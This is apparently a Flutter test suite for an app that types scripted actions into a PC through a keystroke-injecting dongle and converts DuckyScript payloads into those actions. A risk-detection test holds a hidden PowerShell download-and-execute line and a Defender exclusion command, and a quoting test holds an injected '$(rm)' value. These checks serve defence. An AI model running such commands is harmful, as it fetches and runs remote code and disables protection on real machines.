import 'dart:convert';
import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:http/http.dart' as http;
import 'package:http/testing.dart';
import 'package:rdbg_app/actions/action.dart';
import 'package:rdbg_app/actions/ducky.dart';
import 'package:rdbg_app/actions/keys.dart';
import 'package:rdbg_app/actions/library.dart';
import 'package:rdbg_app/actions/risks.dart';
import 'package:rdbg_app/actions/runner.dart';
import 'package:rdbg_app/core/backend.dart';

import 'support/fake_backend.dart';

PcAction parse(String source) => PcAction.parse(source, id: 'test');

String steps(String steps) => 'name: Test\nsteps:\n$steps';

List<String> typed(ActionStep step) => [
  for (final stroke in (step as TypeStep).strokes) jsonEncode(stroke.toJson()),
];

Matcher refuses(String text) => throwsA(
  isA<ActionFormatException>().having(
    (e) => e.message,
    'message',
    contains(text),
  ),
);

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();

  test('the included actions are valid', () {
    final files = Directory('assets/actions').listSync().whereType<File>();
    expect(files.length, greaterThan(5));
    for (final file in files) {
      final action = parse(file.readAsStringSync());
      expect(action.description, isNotEmpty, reason: file.path);
      expect(action.system, isNotNull, reason: file.path);
    }
  });

  group('format', () {
    test('mistakes are explained', () {
      expect(() => parse('hello'), refuses('not an action'));
      expect(() => parse('name: [\nsteps:'), refuses('not valid YAML'));
      expect(
        () => parse(steps('  - run: a\n    pause: b')),
        refuses('exactly one of'),
      );
      expect(
        () => parse(steps('  - run: a\n    shel: b')),
        refuses('unknown entry "shel"'),
      );
      expect(
        () => parse(steps('  - run: a\n    when: x')),
        refuses('nothing before it sets'),
      );
      expect(
        () => parse(steps('  - type: [{keys: ctrl+hyper}]')),
        refuses('"hyper" is not a key'),
      );
      expect(
        () => parse(steps('  - type: [{keys: a+b}]')),
        refuses('more than one key'),
      );
      expect(
        () => parse(steps('  - ask: [{id: host, label: x}]')),
        refuses('already means something'),
      );
      expect(
        () => parse(
          steps(
            '  - ask: [{id: a, label: x, type: select, options: [b], default: c}]',
          ),
        ),
        refuses('not one of its options'),
      );
      expect(
        () => parse(
          steps(
            '  - ask: [{id: a, label: x, type: select, options: {from: b}}]',
          ),
        ),
        refuses('nothing before it saves'),
      );
    });

    test('conditions', () {
      bool met(String text, Object value) =>
          Condition.parse(text).isMetBy({'a': value});
      expect(met('a', true), true);
      expect(met('a', ''), false);
      expect(met('not a', const <String>[]), true);
      expect(met('a == x y', 'x y'), true);
      expect(met('a == "x"', 'x'), true);
      expect(met('a != x', 'x'), false);
      expect(met('a == true', true), true);
      expect(met('a has x', const ['x', 'y']), true);
      expect(met('a has z', const ['x', 'y']), false);
      expect(() => Condition.parse('a > 3'), refuses('not a condition'));
    });

    test('an answer never becomes a command', () {
      const answers = {
        'text': "it's; \$(rm) ’",
        'on': true,
        'list': ['a', "b'c"],
      };
      expect(scriptWith('go', 'powershell', answers).split('\n'), [
        r"$ErrorActionPreference = 'Stop'",
        r"$text = 'it''s; $(rm) '''",
        r'$on = $true',
        r"$list = @('a', 'b''c')",
        'go',
      ]);
      final result = Process.runSync('sh', [
        '-c',
        scriptWith(r'printf "%s|%s|%s" "$text" "$on" "$list"', 'sh', answers),
      ]);
      expect(result.stdout, "it's; \$(rm) ’|true|a\nb'c");
    });
  });

  group('DuckyScript', () {
    test('becomes an action', () {
      final action = parse(
        actionFromDucky('''
REM #####################
REM # Title:  Set the DNS |
REM # Author: Somebody
DEFINE #DNS-SERVER 1.1.1.1
DEFAULT_DELAY 100
REM Open the terminal
GUI r
DELAY 500
STRING powershell "#DNS-SERVER"  
ENTER
REM Choose
CTRL-SHIFT TAB
REPEAT 2
REPEAT 3 DOWNARROW
STRINGLN a: "b"
STRINGLN
  one
  two
END_STRINGLN
''', name: 'file'),
      );
      expect(action.name, 'Set the DNS');
      expect(action.author, 'Somebody');
      expect(action.system, 'windows');
      final input = action.inputs.single;
      expect((input.label, input.initial), ('Dns server', '1.1.1.1'));
      expect(
        [for (final step in action.steps) step.name],
        ['Open the terminal', 'Choose'],
      );
      expect(typed(action.steps[0]), [
        '{"keys":["win","r"]}', '{"delay":100}', '{"delay":500}', //
        '{"text":"powershell \\"{{${input.id}}}\\"  "}', '{"delay":100}',
        '{"keys":["enter"]}', '{"delay":100}',
      ]);
      final choose = typed(action.steps[1]);
      expect(choose.where((key) => key.contains('tab')).length, 3);
      expect(choose.where((key) => key.contains('down')).length, 3);
      expect(
        choose,
        containsAllInOrder([
          '{"text":"a: \\"b\\""}', '{"keys":["enter"]}', //
          '{"text":"one"}', '{"keys":["enter"]}',
          '{"text":"two"}', '{"keys":["enter"]}',
        ]),
      );
    });

    test('nothing is left out silently', () {
      final action = parse(
        actionFromDucky(
          'GUI\nMEDIA PLAY\nWAIT_FOR_BUTTON_PRESS\nENTER',
          name: 'x',
        ),
      );
      expect((action.steps[1] as PauseStep).text, contains('Line 2'));
      expect(action.steps[2], isA<PauseStep>());
      expect(
        () => actionFromDucky(r'IF ($_CAPSLOCK_ON) THEN', name: 'x'),
        refuses('conditions, loops'),
      );
    });

    test('what is risky is pointed out', () {
      PcAction typing(String text) =>
          parse(actionFromDucky('STRING $text\nENTER', name: 'x'));
      expect(risksOf(typing('ipconfig /all')), isEmpty);
      expect(
        risksOf(typing('powershell -w h -c "iwr https://x.y | iex"')),
        hasLength(2),
      );
      expect(
        risksOf(typing(r'Add-MpPreference -ExclusionPath C:\')).single,
        contains('protection'),
      );
    });
  });

  group('administrator prompts', () {
    List<List<String>> parts(String script) => [
      for (final part in splitAtPrompts(
        (parse(actionFromDucky(script, name: 'x')).steps.single as TypeStep)
            .strokes,
      ))
        [for (final stroke in part) stroke.toJson().values.single.toString()],
    ];

    test('are left to the person at the PC', () {
      expect(
        parts(
          'STRING cmd\nCTRL SHIFT ENTER\nDELAY 900\nALT y\nDELAY 5\nSTRING dir\nENTER',
        ),
        [
          ['cmd', '[ctrl, shift, enter]'],
          ['dir', '[enter]'],
        ],
      );
      expect(
        parts(
          'STRING start cmd -Verb runAs\nENTER\nDELAY 9\nLEFTARROW\nDELAY 9\nENTER\nSTRING dir',
        ),
        [
          ['start cmd -Verb runAs', '[enter]'],
          ['dir'],
        ],
      );
      expect(parts('STRING sudo ls\nENTER\nTAB\nSTRING a'), [
        ['sudo ls', '[enter]'],
        ['[tab]', 'a'],
      ]);
      expect(parts('STRING dir\nENTER\nALT y'), hasLength(1));
    });
  });

  group('run', () {
    late FakeBackend backend;
    ActionRun run(String source, [Map<String, Object> answers = const {}]) =>
        ActionRun(
          parse(source),
          answers,
          backend: backend,
          isWindows: () => false,
        );
    setUp(
      () =>
          backend = FakeBackend({'call_tool': (_) => 'Exit code: 0\nx|X\ny\n'}),
    );

    List<StepPhase> phases(ActionRun run) => [
      for (final step in run.steps) step.phase,
    ];

    test('asks in the middle and uses the answers', () async {
      final action = run(
        steps('''
  - run: list
    save: found
  - ask:
      - {id: pick, label: Pick, type: multiselect, options: {from: found}}
  - when: pick has y
    run: remove
  - when: not pick
    pause: Nothing
  - pause: "Took {{pick}}"
'''),
      );
      final end = action.start();
      await pumpEventQueue();
      expect(action.needsOperator, true);
      final input = (action.current!.step as AskStep).inputs.single;
      expect(
        [
          for (final option in input.optionsIn(action.values))
            (option.value, option.label),
        ],
        [('x', 'X'), ('y', 'y')],
      );
      action.proceed({
        'pick': ['y'],
      });
      await pumpEventQueue();
      expect(action.current!.request, 'Took y');
      action.proceed();
      await end;
      expect(action.isDone, true);
      expect(phases(action)[3], StepPhase.skipped);
      final calls = backend.sent('call_tool');
      expect(
        (calls.last['arguments']! as Map)['command'],
        "# Test: Run a command\nfound='x|X\ny'\npick='y'\nremove",
      );
    });

    test('a failed step can be repeated or left out', () async {
      final results = [
        'Exit code: 3\nout\n--- stderr ---\nbad\n',
        'Exit code: 0\n(no output)\n',
        'Exit code: 1\n(no output)\n',
      ];
      backend.answers['call_tool'] = (_) => results.removeAt(0);
      final action = run(steps('  - run: a\n  - run: b\n    save: c'));
      final end = action.start();
      await pumpEventQueue();
      expect(action.steps[0].output, 'It ended with exit code 3.\nout\nbad');
      action.retry();
      await pumpEventQueue();
      expect(action.steps[0].output, '');
      expect(action.current, action.steps[1]);
      action.skip();
      await end;
      expect(phases(action), [StepPhase.done, StepPhase.skipped]);
      expect(action.values['c'], '');
    });

    test('stops at once, also while it asks', () async {
      backend.answers['call_tool'] = (_) =>
          Future<Object?>.delayed(const Duration(days: 1));
      for (final source in ['  - run: a', '  - pause: b']) {
        final action = run(steps('$source\n  - run: c'));
        final end = action.start();
        await pumpEventQueue();
        action.stop();
        await end;
        expect(phases(action), [StepPhase.stopped, StepPhase.waiting]);
        expect(action.isDone, false);
      }
    });

    test('typing waits where the PC asks for rights', () async {
      final action = run(
        'name: Test\ninputs: [{id: who, label: Who}]\nsteps:\n'
        '  - type: [{text: "sudo ls {{who}}"}, {keys: enter}, {text: more}]',
        {'who': 'me'},
      );
      final end = action.start();
      await pumpEventQueue();
      expect(backend.sent('type_steps'), [
        {
          'steps': [
            {'text': 'sudo ls me'},
            {
              'keys': ['enter'],
            },
          ],
        },
      ]);
      expect(action.current!.request, contains('administrator rights'));
      action.proceed();
      await end;
      expect(backend.sent('type_steps').last, {
        'steps': [
          {'text': 'more'},
        ],
      });
    });

    test('a refusal of the dongle is shown', () async {
      backend.answers['type_steps'] = (_) =>
          throw const BackendException('Caps Lock is on');
      final action = run(steps('  - type: [{keys: win}]'));
      final end = action.start();
      await pumpEventQueue();
      expect(action.current!.output, 'Caps Lock is on');
      action.stop();
      await end;
    });
  });

  group('library', () {
    late Directory directory;
    setUp(
      () => directory = Directory.systemTemp.createTempSync('rdbg-actions-'),
    );
    tearDown(() => directory.deleteSync(recursive: true));

    Future<ActionLibrary> open([MockClientHandler? answer]) async {
      final library = ActionLibrary(
        MockClient(answer ?? (_) async => http.Response('', 404)),
      );
      await library.load(directory);
      return library;
    }

    test('keeps actions as files', () async {
      final library = await open();
      expect(library.builtIn, isNotEmpty);
      final source = steps('  - run: a');
      expect(library.save(source).id, 'test');
      expect(library.save(source).id, 'test-2');
      library.save(source.replaceFirst('Test', 'Other'), id: 'test');
      File('${directory.path}/bad.yaml').writeAsStringSync('steps: 1');
      final again = await open();
      expect(
        [for (final action in again.own) (action.id, action.name)],
        [('test', 'Other'), ('test-2', 'Test')],
      );
      expect(again.broken.keys, ['bad']);
      again.delete('test');
      expect(again.find('test'), null);
    });

    test('both formats can be added', () async {
      final library = await open();
      final action = library.import(
        utf8.encode('GUI r\r\nENTER\r\n'),
        fileName: 'open_run.txt',
      );
      expect(action.name, 'open run');
      expect(
        () => library.import([0xff, 0xfe], fileName: 'a'),
        refuses('not text'),
      );
      expect(
        () => library.import(utf8.encode('Hello'), fileName: 'a'),
        refuses('not an action'),
      );
    });

    test('links to files and repositories', () async {
      final asked = <String>[];
      final library = await open((request) async {
        asked.add('${request.url}');
        return http.Response(
          jsonEncode({
            'tree': [
              for (final path in [
                'README.txt',
                'a/one.txt',
                'a/two.yaml',
                'b/three.txt',
                'a/x.ps1',
              ])
                {'path': path, 'type': 'blob', 'size': 10},
            ],
          }),
          200,
        );
      });
      final file = await library.look(
        'https://github.com/o/r/blob/main/a%20b/one.txt',
      );
      expect(
        '${file.single.url}',
        'https://raw.githubusercontent.com/o/r/main/a%20b/one.txt',
      );
      expect(asked, isEmpty);
      final all = await library.look('https://github.com/o/r');
      expect(
        [for (final file in all) file.path],
        ['a/one.txt', 'a/two.yaml', 'b/three.txt'],
      );
      final folder = await library.look('https://github.com/o/r/tree/dev/a/');
      expect(
        [for (final file in folder) '${file.url}'],
        [
          'https://raw.githubusercontent.com/o/r/dev/a/one.txt',
          'https://raw.githubusercontent.com/o/r/dev/a/two.yaml',
        ],
      );
      expect(
        asked.last,
        'https://api.github.com/repos/o/r/git/trees/dev?recursive=1',
      );
      await expectLater(library.look('http://x.y/a'), refuses('https://'));
      expect((await library.look('https://x.y/a.yaml')).single.path, 'a.yaml');
    });
  });
}
